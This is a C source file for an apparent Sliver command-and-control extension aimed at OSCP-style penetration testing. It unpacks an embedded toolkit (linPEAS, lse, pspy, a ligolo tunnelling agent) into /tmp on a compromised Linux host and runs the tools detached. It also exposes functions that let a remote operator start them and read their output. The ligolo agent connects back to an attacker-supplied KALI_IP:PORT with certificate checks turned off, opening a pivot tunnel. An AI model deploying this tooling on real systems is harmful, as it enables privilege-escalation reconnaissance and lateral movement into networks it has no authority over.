#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#include <wordexp.h>

typedef int (*sliver_output)(char *, int);
extern const unsigned char toolkit_start[], toolkit_end[];
static const char *stage_dir = "/tmp/oscp-linux-tools-1.0.1";

struct tool { const char *name; const char *file; int shell; int ligolo; };
static const struct tool tools[] = {
    {"oscp-linpeas", "linpeas.sh", 1, 0},
    {"oscp-lse", "lse.sh", 1, 0},
    {"oscp-pspy", "pspy64", 0, 0},
    {"oscp-ligolo-agent", "ligolo-agent", 0, 1},
};

static int emit(sliver_output cb, const char *message) {
    if (cb && message) cb((char *)message, (int)strlen(message));
    return 0;
}

static int join(char *out, size_t cap, const char *leaf) {
    int n = snprintf(out, cap, "%s/%s", stage_dir, leaf);
    return n > 0 && (size_t)n < cap;
}

static int ensure_staged(sliver_output cb) {
    char sentinel[256];
    if (!join(sentinel, sizeof(sentinel), ".complete")) return emit(cb, "ERROR: stage path too long\n");
    if (access(sentinel, R_OK) == 0) return 1;
    if (mkdir(stage_dir, 0700) < 0 && errno != EEXIST) return emit(cb, "ERROR: cannot create tool directory\n");
    char archive[256];
    if (!join(archive, sizeof(archive), "toolkit.tar.gz")) return emit(cb, "ERROR: archive path too long\n");
    int file = open(archive, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (file < 0) return emit(cb, "ERROR: cannot write embedded archive\n");
    const unsigned char *ptr = toolkit_start;
    size_t remaining = (size_t)(toolkit_end - toolkit_start);
    while (remaining) {
        ssize_t n = write(file, ptr, remaining);
        if (n <= 0) { close(file); return emit(cb, "ERROR: incomplete archive write\n"); }
        ptr += n; remaining -= (size_t)n;
    }
    close(file);
    pid_t pid = fork();
    if (pid < 0) return emit(cb, "ERROR: cannot start extraction\n");
    if (pid == 0) {
        execl("/bin/tar", "tar", "-xzf", archive, "-C", stage_dir, (char *)NULL);
        _exit(127);
    }
    int status = 0;
    char check[256];
    if (!join(check, sizeof(check), "linpeas.sh") ||
        waitpid(pid, &status, 0) < 0 || !WIFEXITED(status) || WEXITSTATUS(status) != 0 || access(check, R_OK) != 0)
        return emit(cb, "ERROR: archive extraction failed\n");
    char binary[256];
    if (join(binary, sizeof(binary), "pspy64")) chmod(binary, 0700);
    if (join(binary, sizeof(binary), "ligolo-agent")) chmod(binary, 0700);
    file = open(sentinel, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (file < 0) return emit(cb, "ERROR: cannot mark extraction complete\n");
    close(file);
    return 1;
}

static int process_info(pid_t pid, unsigned long long *start, char *state) {
    char path[64], line[1024];
    snprintf(path, sizeof(path), "/proc/%ld/stat", (long)pid);
    FILE *file = fopen(path, "r");
    if (!file) return 0;
    int ok = fgets(line, sizeof(line), file) != NULL;
    fclose(file);
    if (!ok) return 0;
    char *rest = strrchr(line, ')');
    if (!rest || rest[1] != ' ') return 0;
    char *save = NULL;
    for (int field = 3; field <= 22; field++) {
        char *value = strtok_r(field == 3 ? rest + 2 : NULL, " ", &save);
        if (!value) return 0;
        if (field == 3) *state = value[0];
        if (field == 22) *start = strtoull(value, NULL, 10);
    }
    return 1;
}

static int run_tool(size_t index, char *args, uint32_t size, sliver_output cb) {
    if (index >= sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool\n");
    if (size > 4096) return emit(cb, "ERROR: arguments too long\n");
    char input[4097] = {0};
    if (args && size) memcpy(input, args, size);
    if (!ensure_staged(cb)) return 0;
    char binary[256], log_path[256], log_name[100];
    if (!join(binary, sizeof(binary), tools[index].file)) return emit(cb, "ERROR: tool path too long\n");
    snprintf(log_name, sizeof(log_name), "%s.log", tools[index].name);
    if (!join(log_path, sizeof(log_path), log_name)) return emit(cb, "ERROR: log path too long\n");

    wordexp_t parsed = {0};
    if (!tools[index].ligolo && size && wordexp(input, &parsed, WRDE_NOCMD) != 0)
        return emit(cb, "ERROR: invalid tool arguments\n");
    if (tools[index].ligolo && (!size || strchr(input, ' ') || !strchr(input, ':')))
        return emit(cb, "ERROR: supply KALI_IP:PORT\n");
    pid_t pid = fork();
    if (pid < 0) { wordfree(&parsed); return emit(cb, "ERROR: cannot start tool\n"); }
    if (pid == 0) {
        setsid();
        int log = open(log_path, O_CREAT | O_TRUNC | O_WRONLY, 0600);
        int in = open("/dev/null", O_RDONLY);
        if (log < 0 || in < 0) _exit(126);
        dup2(log, STDOUT_FILENO); dup2(log, STDERR_FILENO); dup2(in, STDIN_FILENO);
        close(log); close(in);
        if (tools[index].ligolo) {
            execl(binary, binary, "-connect", input, "-ignore-cert", "-retry", (char *)NULL);
        } else {
            size_t extra = parsed.we_wordc;
            char **argv = (char **)calloc(extra + 4, sizeof(char *));
            if (!argv) _exit(125);
            size_t at = 0;
            if (tools[index].shell) argv[at++] = "/bin/sh";
            argv[at++] = binary;
            for (size_t i = 0; i < extra; i++) argv[at++] = parsed.we_wordv[i];
            argv[at] = NULL;
            execv(argv[0], argv);
        }
        _exit(127);
    }
    wordfree(&parsed);
    char state_name[100], state_path[256];
    snprintf(state_name, sizeof(state_name), "%s.state", tools[index].name);
    if (join(state_path, sizeof(state_path), state_name)) {
        unsigned long long start = 0; char state = 0;
        process_info(pid, &start, &state);
        FILE *record = fopen(state_path, "w");
        if (record) { fprintf(record, "%ld %llu\n", (long)pid, start); fclose(record); }
    }
    char message[256];
    snprintf(message, sizeof(message), "STARTED %s pid=%ld; read output with oscp-linux-output %s\n",
             tools[index].name, (long)pid, tools[index].name);
    return emit(cb, message);
}

static void status_one(size_t index, char *message, size_t cap) {
    char log_name[100], state_name[100], log_path[256], state_path[256];
    snprintf(log_name, sizeof(log_name), "%s.log", tools[index].name);
    snprintf(state_name, sizeof(state_name), "%s.state", tools[index].name);
    if (!join(log_path, sizeof(log_path), log_name) || !join(state_path, sizeof(state_path), state_name))
        { snprintf(message, cap, "ERROR: status path too long\n"); return; }
    struct stat attrs;
    int has_log = stat(log_path, &attrs) == 0;
    unsigned long long bytes = has_log ? (unsigned long long)attrs.st_size : 0;
    const char *status = has_log ? "UNTRACKED" : "NOT_STARTED";
    long pid = 0;
    FILE *record = fopen(state_path, "r");
    if (record) {
        unsigned long long saved = 0;
        int valid = fscanf(record, "%ld %llu", &pid, &saved) == 2;
        fclose(record);
        if (valid && pid > 0) {
            unsigned long long current = 0; char state = 0;
            if (process_info((pid_t)pid, &current, &state) && saved && current == saved)
                status = (state == 'Z' || state == 'X') ? "FINISHED" : "RUNNING";
            else status = "FINISHED";
        } else status = "UNKNOWN";
    }
    snprintf(message, cap, "%s %-11s pid=%ld bytes=%llu log=%s\n",
             tools[index].name, status, pid, bytes, log_path);
}

static int status_tool(char *args, uint32_t size, sliver_output cb) {
    if (size > 100) return emit(cb, "ERROR: tool name too long\n");
    if (args && size) {
        char name[101] = {0}; memcpy(name, args, size);
        size_t len = strlen(name);
        while (len && (name[len-1] == ' ' || name[len-1] == '\r' || name[len-1] == '\n')) name[--len] = 0;
        for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++)
            if (strcmp(name, tools[i].name) == 0) {
                char message[500]; status_one(i, message, sizeof(message));
                return emit(cb, message);
            }
        return emit(cb, "ERROR: unknown tool name\n");
    }
    char listing[4096] = {0};
    size_t used = 0;
    for (size_t i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) {
        char line[500]; status_one(i, line, sizeof(line));
        size_t length = strlen(line);
        if (used + length >= sizeof(listing)) break;
        memcpy(listing + used, line, length);
        used += length;
    }
    return emit(cb, listing);
}

static int output_tool(char *args, uint32_t size, sliver_output cb) {
    if (!args || !size || size > 100) return emit(cb, "ERROR: supply tool name\n");
    char name[101] = {0}; memcpy(name, args, size);
    size_t len = strlen(name);
    while (len && (name[len - 1] == ' ' || name[len - 1] == '\r' || name[len - 1] == '\n')) name[--len] = 0;
    size_t i;
    for (i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) if (strcmp(name, tools[i].name) == 0) break;
    if (i == sizeof(tools)/sizeof(tools[0])) return emit(cb, "ERROR: unknown tool name\n");
    char log_path[256], log_name[128];
    snprintf(log_name, sizeof(log_name), "%s.log", name);
    if (!join(log_path, sizeof(log_path), log_name)) return emit(cb, "ERROR: log path too long\n");
    int file = open(log_path, O_RDONLY);
    if (file < 0) return emit(cb, "ERROR: no output file yet\n");
    off_t length = lseek(file, 0, SEEK_END);
    if (length < 0) { close(file); return emit(cb, "ERROR: cannot read output size\n"); }
    const char *notice = "[showing last 256 KiB]\n";
    size_t prefix = 0;
    if (length > 262144) {
        if (lseek(file, -262144, SEEK_END) < 0) { close(file); return emit(cb, "ERROR: cannot seek output\n"); }
        prefix = strlen(notice);
    } else lseek(file, 0, SEEK_SET);
    char *buffer = (char *)malloc(262144 + prefix);
    if (!buffer) { close(file); return emit(cb, "ERROR: out of memory\n"); }
    if (prefix) memcpy(buffer, notice, prefix);
    ssize_t n = read(file, buffer + prefix, 262144);
    close(file);
    if (n > 0 && cb) cb(buffer, (int)(prefix + n));
    if (n == 0) emit(cb, "[no output yet]\n");
    if (n < 0) emit(cb, "ERROR: reading output failed\n");
    free(buffer);
    return 0;
}

#define EXPORT_TOOL(symbol, index) __attribute__((visibility("default"))) int symbol(char *a, uint32_t s, sliver_output c) { return run_tool(index,a,s,c); }
EXPORT_TOOL(OsCpLinPEAS, 0)
EXPORT_TOOL(OsCpLSE, 1)
EXPORT_TOOL(OsCpPspy, 2)
EXPORT_TOOL(OsCpLinuxLigolo, 3)
__attribute__((visibility("default"))) int OsCpLinuxOutput(char *a, uint32_t s, sliver_output c) { return output_tool(a,s,c); }
__attribute__((visibility("default"))) int OsCpLinuxStatus(char *a, uint32_t s, sliver_output c) { return status_tool(a,s,c); }
